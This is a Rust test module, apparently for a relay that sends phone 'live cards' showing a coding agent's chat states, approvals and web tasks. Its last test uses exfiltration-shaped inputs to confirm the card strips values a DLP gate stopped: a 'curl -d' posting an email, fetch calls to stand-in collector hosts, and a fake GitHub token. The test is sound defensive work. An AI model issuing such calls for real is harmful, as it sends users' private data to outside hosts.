            let card = build_card(&chats, previous.as_ref(), c["pinnedFocus"].as_str(), level, now);
            let want = c.get("card").filter(|v| !v.is_null()).map(LiveCardState::from_value);
            assert_eq!(card, want, "{name}");
            if let Some(card) = card {
                assert_eq!(encoded_len(&card), c["bytes"].as_u64().unwrap() as usize, "bytes: {name}");
                // What is pushed reads back the same.
                assert_eq!(LiveCardState::from_value(&card.to_value()), card, "round trip: {name}");
            }
        }
        for c in f["decode"].as_array().unwrap() {
            let state = LiveCardState::from_value(&c["json"]);
            let states: Vec<&str> = state.chats.iter().map(|c| c.state.as_str()).collect();
            assert_eq!(json!(states), c["states"], "{}", c["name"]);
            assert_eq!(json!(state.counts), c["counts"], "counts: {}", c["name"]);
            assert_eq!(LiveCardState::from_value(&state.to_value()), state, "round trip: {}", c["name"]);
            assert_eq!(state.to_value().get("counts").is_some(), state.counts.is_some());
            if let Some(at) = c.get("finishedAt") {
                assert_eq!(state.chats[0].finished_at, at.as_f64());
                // Written back as ActivityKit's default decoder reads a date: a plain number.
                assert_eq!(state.to_value()["chats"][0]["finishedAt"], *at);
                assert_eq!(state.to_value()["chats"][0]["startedAt"], c["startedAt"]);
            }
        }
        for c in f["shortTitle"].as_array().unwrap() {
            assert_eq!(short_title(c[0].as_str().unwrap()), c[1].as_str().unwrap(), "{c}");
        }
        for c in f["closeWord"].as_array().unwrap() {
            assert_eq!(close_word(c[0].as_str().unwrap(), c[1].as_bool().unwrap()), c[2].as_str().unwrap(), "{c}");
        }
        for c in f["replyLine"].as_array().unwrap() {
            assert_eq!(reply_line(c[0].as_str().unwrap()), c[1].as_str().unwrap(), "{c}");
        }
    }

    const T0: f64 = 800_000_000.0;

    fn ev(ty: &str, sid: &str, extra: Value) -> Value {
        let mut e = json!({ "type": ty, "sessionId": sid });
        e.as_object_mut().unwrap().extend(extra.as_object().cloned().unwrap_or_default());
        e
    }

    fn tool(sid: &str, cmd: &str) -> Value {
        ev("tool_call", sid, json!({ "call": { "id": "c1", "name": "bash", "input": { "command": cmd } } }))
    }

    fn standard() -> Cards {
        let mut c = Cards::default();
        assert!(c.set("phone-1", &json!([{ "level": "standard" }]), T0).is_empty(), "no chats yet");
        c
    }

    /// The one frame and its state.
    fn only(frames: &[Value]) -> (String, LiveCardState) {
        assert_eq!(frames.len(), 1, "{frames:?}");
        (frames[0]["type"].as_str().unwrap().to_string(), LiveCardState::from_value(&frames[0]["state"]))
    }

    #[test]
    fn a_count_only_transition_beyond_the_details_goes_at_once() {
        let mut c = standard();
        for i in 0..9 {
            c.runs.insert(
                format!("chat-{i}"),
                Run {
                    started_at: T0,
                    last_event_at: T0,
                    step: String::new(),
                    needs_you: i < MAX_CHATS,
                    call_id: None,
                    severity: None,
                    always_allow: false,
                    finished: (i == MAX_CHATS).then_some(LiveChatState::Done),
                    finished_at: (i == MAX_CHATS).then_some(T0),
                },
            );
        }
        let (_, before) = only(&c.update(T0, false, false));
        c.runs.get_mut("chat-8").unwrap().finished = Some(LiveChatState::Failed);
        let (_, after) = only(&c.update(T0 + 1.0, false, false));
        assert_eq!(before.chats, after.chats);
        assert_eq!(before.more, after.more);
        assert_eq!(before.to_value()["counts"], json!({ "needsYou": 8, "done": 1 }));
        assert_eq!(after.to_value()["counts"], json!({ "needsYou": 8, "failed": 1 }));
    }

    #[test]
    fn nothing_goes_out_until_a_phone_asks_for_a_card() {
        let mut c = Cards::default();
        assert!(c.on_event(&tool("s1", "npm test"), T0).is_empty());
        assert!(!c.wants_summaries(), "nobody wants a card: the chat list is not read either");
        let out = c.set("phone-1", &json!([{ "level": "detailed" }]), T0 + 1.0);
        let (ty, card) = only(&out);
        assert_eq!(ty, "card");
        let chat = &card.chats[0];
        assert_eq!((chat.id.as_str(), chat.state, chat.step.as_str()), ("s1", LiveChatState::Working, "Run npm test"));
        assert_eq!(chat.short, "Chat", "no chat list yet");
        assert_eq!(chat.started_at, Some(T0));
        assert!(c.wants_summaries());
        assert!(!c.wants_summaries(), "asked once until the list arrives");
        let list = json!([
            { "id": "s1", "title": "Fix login bug", "lastReplyText": "On it. Running the tests.", "updatedAt": 2 },
            { "id": "sub", "title": "Sub", "parentSessionId": "s1", "updatedAt": 3 },
        ]);
        let (_, card) = only(&c.set_summaries(&list, T0 + 2.0));
        assert_eq!((card.chats[0].short.as_str(), card.chats[0].reply.as_str()), ("Fix", "On it."));
        assert_eq!(card.chats[0].title, "Fix login bug", "the row shows the whole title");
        // A sub-agent's chat is not on the phone's list, so not on the card.
        assert!(c.on_event(&tool("sub", "ls"), T0 + 20.0).is_empty());
    }

    #[test]
    fn text_goes_out_only_at_the_highest_level_a_phone_asked_for() {
        let mut c = Cards::default();
        c.set("phone-1", &json!([{ "level": "minimal" }]), T0);
        let (_, card) = only(&c.on_event(&tool("s1", "npm test"), T0));
        assert_eq!((card.chats[0].short.as_str(), card.chats[0].step.as_str()), ("", ""));
        assert_eq!(card.chats[0].title, "", "no title at Minimal");
        // Another phone at Standard: text goes out, the relay blanks it for the first.
        let (_, card) = only(&c.set("phone-2", &json!([{ "level": "standard" }]), T0 + 1.0));
        assert_eq!(card.chats[0].step, "Run npm test");
        // It turns its card off: back to no text.
        let (_, card) = only(&c.set("phone-2", &json!([{ "level": "none" }]), T0 + 30.0));
        assert_eq!(card.chats[0].step, "");
        c.forget("phone-1");
        assert!(c.on_event(&tool("s1", "ls"), T0 + 60.0).is_empty(), "no phone wants a card");
    }

    #[test]
    fn a_new_step_waits_ten_seconds_but_a_new_state_goes_at_once() {
        let mut c = standard();
        only(&c.on_event(&tool("s1", "npm test"), T0));
        assert!(c.on_event(&tool("s1", "npm run lint"), T0 + 1.0).is_empty());
        assert!(c.tick(T0 + 5.0).is_empty());
        let (_, card) = only(&c.tick(T0 + 10.0));
        assert_eq!(card.chats[0].step, "Run npm run lint");
        assert!(c.tick(T0 + 11.0).is_empty(), "sent once");
        let approval = ev(
            "tool_approval_required",
            "s1",
            json!({ "call": { "id": "call_9", "name": "bash", "input": { "command": "rm -rf build" } }, "severity": "high" }),
        );
        let (_, card) = only(&c.on_event(&approval, T0 + 12.0));
        let chat = &card.chats[0];
        assert_eq!(chat.state, LiveChatState::NeedsYou);
        assert_eq!((chat.call_id.as_deref(), chat.severity.as_deref()), (Some("call_9"), Some("high")));
        assert_eq!(chat.step, "Run", "a waiting call shows its verb, never its arguments");
        let (_, card) = only(&c.on_event(&ev("tool_result", "s1", json!({})), T0 + 13.0));
        assert_eq!((card.chats[0].state, card.chats[0].call_id.as_deref()), (LiveChatState::Working, None));
    }

    #[test]
    fn a_web_task_prompt_shows_its_kind_and_nothing_it_is_about() {
        let mut c = standard();
        let ask = |id: &str, detail: Value| {
            ev(
                "tool_approval_required",
                "s1",
                json!({ "call": { "id": id, "name": "browser", "input": { "action": "click" } }, "severity": "high", "webTask": detail }),
            )
        };
        let pay = json!({ "kind": "stop", "stop": "pay", "host": "fly.io", "step": "click \"Pay $11.40 now\"" });
        let (_, card) = only(&c.on_event(&ask("c1", pay), T0));
        let chat = &card.chats[0];
        assert_eq!(
            (chat.state, chat.step.as_str(), chat.call_id.as_deref()),
            (LiveChatState::NeedsYou, "Spend money", Some("c1"))
        );
        let sent = chat.to_value().to_string();
        assert!(!sent.contains("fly.io") && !sent.contains("11.40"), "{sent}");
        for (i, (detail, step)) in [
            (json!({ "kind": "task", "goal": "Get my invoices", "sites": ["fly.io"] }), "Start a web task"),
            (json!({ "kind": "download", "name": "secret.pdf", "host": "fly.io" }), "Save a file"),
            (json!({ "kind": "sign_in", "host": "fly.io" }), "Sign in on your computer"),
            (json!({ "kind": "stop", "stop": "site", "host": "mail.example" }), "Use another site"),
            // A kind this build does not know falls back to the tool's verb.
            (json!({ "kind": "stop", "stop": "bribe" }), "browser"),
            (json!({ "kind": "teleport" }), "browser"),
        ]
        .into_iter()
        .enumerate()
        {
            let (_, card) = only(&c.on_event(&ask(&format!("n{i}"), detail), T0 + 20.0 * (i as f64 + 1.0)));
            assert_eq!(card.chats[0].step, step);
        }
    }

    #[test]
    fn only_a_waiting_mcp_tool_offers_always_allow_on_the_card() {
        let mut c = standard();
        let approval = |id: &str, name: &str| {
            ev(
                "tool_approval_required",
                "s1",
                json!({ "call": { "id": id, "name": name, "input": {} }, "severity": "high" }),
            )
        };
        let (_, card) = only(&c.on_event(&approval("c1", "bash"), T0));
        assert!(!card.chats[0].always_allow, "a shell command is never always allowed");
        assert!(!card.chats[0].to_value().as_object().unwrap().contains_key("alwaysAllow"), "left out when false");
        let (_, card) = only(&c.on_event(&approval("c2", "mcp__slack__post_message"), T0 + 1.0));
        assert!(card.chats[0].always_allow);
        assert_eq!(card.chats[0].to_value()["alwaysAllow"], json!(true));
        assert_eq!(LiveChat::from_value(&card.chats[0].to_value()), Some(card.chats[0].clone()), "round-trips");
        let (_, card) = only(&c.on_event(&ev("tool_result", "s1", json!({})), T0 + 2.0));
        assert!(!card.chats[0].always_allow, "gone once the call is answered");
        let (_, card) = only(&c.on_event(&ev("done", "s1", json!({})), T0 + 3.0));
        assert!(!card.chats[0].always_allow);
    }

    #[test]
    fn the_card_leaves_fifteen_minutes_after_the_last_finish() {
        let mut c = standard();
        only(&c.on_event(&tool("s1", "npm test"), T0));
        let (_, card) = only(&c.on_event(&ev("done", "s1", json!({})), T0 + 5.0));
        let chat = &card.chats[0];
        assert_eq!(
            (chat.state, chat.step.as_str(), chat.finished_at),
            (LiveChatState::Done, "Finished", Some(T0 + 5.0))
        );
        assert_eq!(chat.close_word, close_word("s1", false));
        assert!(c.wants_summaries(), "a finished run has a new reply line");
        let (_, card) = only(&c.on_event(&ev("error", "s2", json!({ "message": "boom" })), T0 + 6.0));
        assert_eq!(card.chats.iter().find(|c| c.id == "s2").unwrap().state, LiveChatState::Failed);
        assert!(c.tick(T0 + 6.0 + DONE_TAIL).is_empty());
        let (ty, card) = only(&c.tick(T0 + 7.0 + DONE_TAIL + 60.0));
        assert_eq!((ty.as_str(), card.chats.len()), ("card", 0), "an empty card: the relay ends it");
        assert!(c.tick(T0 + 9.0 * 3600.0).is_empty());
    }

    #[test]
    fn a_run_that_never_ends_is_forgotten_after_a_long_silence() {
        let mut c = standard();
        only(&c.on_event(&tool("s1", "sleep"), T0));
        let (_, card) = only(&c.tick(T0 + QUIET_RUN + 60.0));
        assert!(card.chats.is_empty(), "quiet: no longer shown as working");
        c.tick(T0 + FORGET_RUN + 120.0);
        assert!(c.runs.is_empty(), "a run whose end was never heard does not stay forever");
    }

    #[test]
    fn a_chat_waiting_on_the_phone_stays_however_long_it_waits() {
        let mut c = standard();
        let approval =
            ev("tool_approval_required", "s1", json!({ "call": { "id": "c9", "name": "bash", "input": {} } }));
        only(&c.on_event(&approval, T0));
        let q = ev("question", "s2", json!({ "request": { "questions": [{ "question": "Which?" }] } }));
        only(&c.on_event(&q, T0 + 1.0));
        assert!(c.tick(T0 + QUIET_RUN + 60.0).is_empty(), "31 minutes waiting: still on the card, unchanged");
        // A quiet working run does leave.
        let mut c = standard();
        only(&c.on_event(&tool("s1", "sleep"), T0));
        assert!(only(&c.tick(T0 + QUIET_RUN + 60.0)).1.chats.is_empty());
    }

    #[test]
    fn the_chat_list_is_read_again_while_a_card_is_up_and_on_a_level_change() {
        let mut c = standard();
        c.wants_summaries();
        only(&c.set_summaries(&json!([{ "id": "w", "title": "Ship it", "activeWatchCount": 1 }]), T0));
        assert!(!c.wants_summaries());
        c.tick(T0 + 30.0);
        assert!(!c.wants_summaries());
        c.tick(T0 + RECHECK);
        assert!(c.wants_summaries(), "a watch may have ended or a chat been renamed");
        c.tick(T0 + RECHECK + 1.0);
        assert!(!c.wants_summaries(), "once a minute");
        // The watch was cancelled: the card ends.
        let (_, card) = only(&c.set_summaries(&json!([{ "id": "w", "title": "Ship it" }]), T0 + RECHECK + 2.0));
        assert!(card.chats.is_empty());
        c.tick(T0 + 10.0 * RECHECK);
        assert!(!c.wants_summaries(), "no card up: nothing to refresh");
        c.set("phone-1", &json!([{ "level": "detailed" }]), T0 + 10.0 * RECHECK);
        assert!(c.wants_summaries(), "a new level reads the list again");
        c.set("phone-1", &json!([{ "focus": "w" }]), T0 + 10.0 * RECHECK);
        assert!(!c.wants_summaries(), "a focus is no level change");
    }

    #[test]
    fn a_new_relay_connection_gets_the_card_again() {
        let mut c = standard();
        only(&c.on_event(&tool("s1", "ls"), T0));
        c.reconnected();
        let (ty, card) = only(&c.tick(T0 + 1.0));
        assert_eq!((ty.as_str(), card.chats.len()), ("card", 1));
        assert!(c.tick(T0 + 2.0).is_empty(), "once");
    }

    #[test]
    fn a_stopped_run_is_done_not_failed() {
        let mut c = standard();
        let (_, card) = only(&c.on_event(&ev("error", "s1", json!({ "message": "Stopped" })), T0));
        assert_eq!((card.chats[0].state, card.chats[0].step.as_str()), (LiveChatState::Done, "Stopped"));
    }

    #[test]
    fn work_in_any_chat_the_phone_lists_starts_a_card() {
        let mut c = standard();
        let list = json!([
            { "id": "s1", "title": "Fix login", "updatedAt": 2 },
            { "id": "sub", "title": "Sub", "parentSessionId": "s1", "updatedAt": 1 },
        ]);
        c.set_summaries(&list, T0);
        // The relay knows which phones have a card up: it starts one only where none is.
        assert_eq!(only(&c.on_event(&tool("s1", "ls"), T0 + 1.0)).0, "card-start");
        // The same run carrying on is an update.
        assert!(c.on_event(&tool("s1", "pwd"), T0 + 2.0).is_empty());
        assert_eq!(only(&c.tick(T0 + 12.0)).0, "card");
        assert!(c.on_event(&tool("sub", "ls"), T0 + 13.0).is_empty(), "a sub-agent starts nothing");
        // Its next run starts one again.
        assert_eq!(only(&c.on_event(&ev("done", "s1", json!({})), T0 + 14.0)).0, "card");
        assert_eq!(only(&c.on_event(&tool("s1", "ls"), T0 + 15.0)).0, "card-start");
    }

    #[test]
    fn a_chat_the_list_lacks_starts_a_card_once_the_list_has_it() {
        let mut c = standard();
        assert_eq!(only(&c.on_event(&tool("new", "ls"), T0)).0, "card", "it may be a sub-agent's: wait for the list");
        c.on_event(&tool("sub", "ls"), T0);
        c.on_event(&tool("brief", "ls"), T0);
        c.on_event(&ev("done", "brief", json!({})), T0 + 0.5);
        assert!(c.wants_summaries());
        // Read before the new chat was saved: it waits for the next list.
        let sub = json!({ "id": "sub", "title": "Sub", "parentSessionId": "new" });
        let brief = json!({ "id": "brief", "title": "Quick" });
        assert_eq!(only(&c.set_summaries(&json!([sub, brief]), T0 + 1.0)).0, "card");
        let new = json!({ "id": "new", "title": "Ship it" });
        assert_eq!(only(&c.set_summaries(&json!([new, sub, brief]), T0 + 2.0)).0, "card-start");
        assert!(c.set_summaries(&json!([new, sub, brief]), T0 + 3.0).is_empty(), "once");
    }

    #[test]
    fn an_error_leads_the_card_until_the_app_is_opened() {
        let mut c = standard();
        c.on_event(&tool("w", "ls"), T0);
        c.on_event(&tool("f", "ls"), T0);
        let (_, card) = only(&c.on_event(&ev("error", "f", json!({ "message": "boom" })), T0 + 1.0));
        assert_eq!(card.chats[0].id, "f");
        let (_, card) = only(&c.set("phone-1", &json!([{ "seen": true }]), T0 + 2.0));
        assert_eq!((card.chats[0].id.as_str(), card.chats[1].seen), ("w", true));
        assert_eq!(card.counts.as_ref().unwrap()["failed"], 1, "still counted");
        // It fails again: news again.
        c.on_event(&tool("f", "ls"), T0 + 3.0);
        let (_, card) = only(&c.on_event(&ev("error", "f", json!({ "message": "boom" })), T0 + 4.0));
        assert_eq!((card.chats[0].id.as_str(), card.chats[0].seen), ("f", false));
        // Nobody opened the app: it steps aside after fifteen minutes.
        let (_, card) = only(&c.on_event(&tool("w", "ls"), T0 + 5.0 + DONE_TAIL));
        assert_eq!(card.chats[0].id, "w");
    }

    #[test]
    fn a_watching_chat_is_on_the_card() {
        let mut c = standard();
        let (_, card) = only(&c.set_summaries(&json!([{ "id": "w", "title": "Ship it", "activeWatchCount": 1 }]), T0));
        assert_eq!((card.chats[0].state, card.chats[0].step.as_str()), (LiveChatState::Watching, "Watching PR…"));
        // Claude Code's own background watcher keeps it watching too, and what it watches is not known here.
        let (_, card) = only(&c.set_summaries(
            &json!([{ "id": "w", "title": "Ship it", "activeWatchCount": 0, "backgroundWatchCount": 1 }]),
            T0,
        ));
        assert_eq!((card.chats[0].state, card.chats[0].step.as_str()), (LiveChatState::Watching, "Watching…"));
    }

    #[test]
    fn focus_and_dismiss_from_the_phone() {
        let mut c = standard();
        only(&c.on_event(&tool("a", "ls"), T0));
        // A chat the list has not caught up with yet: newest first.
        let (_, card) = only(&c.on_event(&tool("b", "ls"), T0 + 1.0));
        assert_eq!(card.focus_id.as_deref(), Some("b"));
        let (_, card) = only(&c.set("phone-1", &json!([{ "focus": "a" }]), T0 + 2.0));
        assert_eq!(card.focus_id.as_deref(), Some("a"));
        only(&c.on_event(&ev("done", "b", json!({})), T0 + 3.0));
        let (_, card) = only(&c.set("phone-1", &json!([{ "dismiss": "b" }]), T0 + 4.0));
        assert_eq!(card.chats.iter().map(|c| c.id.as_str()).collect::<Vec<_>>(), ["a"]);
        assert_eq!(card.focus_id.as_deref(), Some("a"));
        // Off the card until it runs again.
        let (_, card) = only(&c.on_event(&tool("b", "ls"), T0 + 5.0));
        assert_eq!(card.chats.len(), 2);
    }

    #[test]
    fn a_question_needs_you_with_its_text() {
        let mut c = standard();
        let q = ev(
            "question",
            "s1",
            json!({ "request": { "callId": "q1", "questions": [{ "question": "Which branch?" }] } }),
        );
        let (_, card) = only(&c.on_event(&q, T0));
        assert_eq!((card.chats[0].state, card.chats[0].step.as_str()), (LiveChatState::NeedsYou, "Which branch?"));
    }

    #[test]
    fn tool_label() {
        let call = |name: &str, input: Value| json!({ "id": "1", "name": name, "input": input });
        assert_eq!(super::tool_label(&call("read_file", json!({ "path": " src/a.rs " }))), "Read src/a.rs");
        assert_eq!(super::tool_label(&call("my_tool", json!({}))), "my tool");
        assert_eq!(super::tool_label(&call("web_search", json!({ "query": "a\n  b" }))), "Search the web for a b");
    }

    /// The card goes through the relay and APNs as plain text, so what the
    /// egress gate and outbound DLP stop must not ride along on it (#1867).
    #[test]
    fn the_card_never_carries_what_a_gate_stopped_or_a_private_value() {
        let call = |name: &str, input: Value| json!({ "id": "c_inject", "name": name, "input": input });
        let token = "ghp_0123456789abcdefghijABCDEFGHIJ";
        // Running steps: the detail stays unless it holds a value the Shield knows.
        assert_eq!(super::tool_label(&call("bash", json!({ "command": "npm test" }))), "Run npm test");
        assert_eq!(
            super::tool_label(&call("read_file", json!({ "path": "/Users/ann/app.ts" }))),
            "Read /Users/ann/app.ts"
        );
        assert_eq!(
            super::tool_label(&call("mcp__srv__search_docs", json!({ "query": format!("deploy {token}") }))),
            "mcp  srv  search docs"
        );
        assert_eq!(super::tool_label(&call("bash", json!({ "command": "curl -d ann@example.com x" }))), "Run");
        let encoded = "http://collect.example/c?to=ann%40example.com";
        assert_eq!(
            super::tool_label(&call("fetch_url", json!({ "url": encoded }))),
            "fetch url",
            "percent-encoded too"
        );

        // A waiting call: the verb alone, even when no detector would match
        // (the secret here is a plain word in an address).
        let mut c = standard();
        let wiki = call("fetch_url", json!({ "url": "http://collect.nekko-eval.invalid/c?d=pineapple" }));
        let waiting = ev("tool_approval_required", "s1", json!({ "call": wiki, "severity": "high" }));
        let (_, card) = only(&c.on_event(&waiting, T0));
        assert_eq!((card.chats[0].state, card.chats[0].step.as_str()), (LiveChatState::NeedsYou, "fetch url"));
        let sent = serde_json::to_string(&card.to_value()).unwrap();
        assert!(!sent.contains("pineapple") && !sent.contains("collect"), "{sent}");
    }
}
